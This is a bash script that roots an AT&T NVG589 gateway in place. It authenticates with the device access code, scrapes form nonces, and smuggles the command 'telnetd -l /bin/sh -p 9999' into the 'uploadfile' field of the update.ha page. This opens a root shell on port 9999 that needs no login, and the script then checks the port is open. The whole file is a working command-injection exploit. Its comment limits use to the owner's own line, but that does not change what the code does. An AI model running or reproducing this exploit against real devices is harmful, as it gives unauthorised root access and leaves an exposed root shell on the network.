#!/usr/bin/env bash
# root-nvg589.sh — root an AT&T NVG589 in place (no firmware downgrade) via an
# update.ha command injection, by spawning telnetd on port 9999 (root shell, no login).
#
# Verified on firmware 9.2.2h0d79. Non-destructive: nothing is flashed.
# USE ONLY on a gateway on your own AT&T line.
#
# Usage: ./root-nvg589.sh [gateway_ip]   (default 192.168.1.254)
set -euo pipefail

GW="${1:-192.168.1.254}"
CJ="$(mktemp)"
trap 'rm -f "$CJ"' EXIT

read -rsp "Device access code (from the gateway label): " AC; echo

nonce() { # fetch the hidden nonce from a cgi page: nonce <path>
  curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/$1" \
    | grep -io "<input[^>]*nonce[^>]*>" | grep -io "value=['\"][^'\"]*" \
    | sed -E "s/value=['\"]//" | head -1
}

echo "[*] fetching login nonce"
N1="$(nonce ipalloc.ha)"; [ -n "$N1" ] || { echo "no login nonce"; exit 1; }

echo "[*] authenticating"
curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/login.ha" \
  --data-urlencode "nonce=$N1" --data-urlencode "password=$AC" --data-urlencode "Continue=Continue" \
  -H "Origin: http://$GW" -H "Referer: http://$GW/cgi-bin/ipalloc.ha" -o /dev/null

echo "[*] fetching update.ha nonce"
N2="$(nonce update.ha)"; [ -n "$N2" ] || { echo "no update.ha nonce (auth failed?)"; exit 1; }

echo "[*] injecting telnetd on :9999"
curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/update.ha" \
  -F "nonce=$N2" -F "Cancel=Cancel" -F "uploadfile=a && telnetd -l /bin/sh -p 9999" \
  -H "Origin: http://$GW" -H "Referer: http://$GW/cgi-bin/update.ha" -o /dev/null

sleep 3
if (exec 3<>"/dev/tcp/$GW/9999") 2>/dev/null; then
  echo "[+] ROOT SHELL OPEN -> nc $GW 9999   (bare /bin/sh, type blind; 'cat /proc/mtd' to start)"
else
  echo "[-] port 9999 closed; injection likely patched on this firmware"
  exit 1
fi
